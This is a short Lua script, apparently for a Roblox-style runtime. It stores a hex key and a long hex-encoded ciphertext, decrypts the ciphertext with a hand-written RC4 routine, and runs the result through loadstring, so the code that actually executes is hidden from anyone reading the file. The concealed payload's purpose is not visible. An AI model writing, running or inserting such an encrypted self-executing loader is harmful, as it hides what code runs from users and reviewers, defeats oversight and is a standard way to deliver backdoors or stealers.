--[[ ⚓ El Capitan on top ]]
local k="c168e714265041a9e1b49ee9da9acdfd1892fafea5640431329ff062609b7f3a"
local d="9eeebd733d30a1a6086e47c40cca8362202b35a3474e5834d0b1317906940b3df9f69d91c56c4a197a3131f7447159acc80f46b8d559445243fbba859e9cd30636cbd74d6fbc962885a7b07117867f443dc7ffe32658f5977a39134bd20a371231d5e3e95139505cd9a21262b173a60ed1171e12f08b882b33c51ffeb98995ef82d645ff587e9bb9cc553b29367cfb164ca7e22481bd4810b829af22b8b7a0221313c99507bd5dd5d54f4bbc36a5e277c1753751ba946314b28e2c654e62eff38274e7da8a4d395dd9d2a6cccbe685b0c34b9672a949881f7ea364e300d21d4fa7ff664dbb1a4e3e8330e98fa2e9f950f1258a890c45886a38200ceb114be7c79796c09d188fd039a75591fe9682423bda49c781b62254e989865e549f23ae8f7f780041d0c438cc5c41f93e8f0a3f412c28388b3e8a351d113662e2c042bebbabb2da112d4072d7d992607cddec02f1e0a16c491f06bb90a14702c6b9fb2ffbc5bd15cffae7f5dbd5b0c7b1641a22ac"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
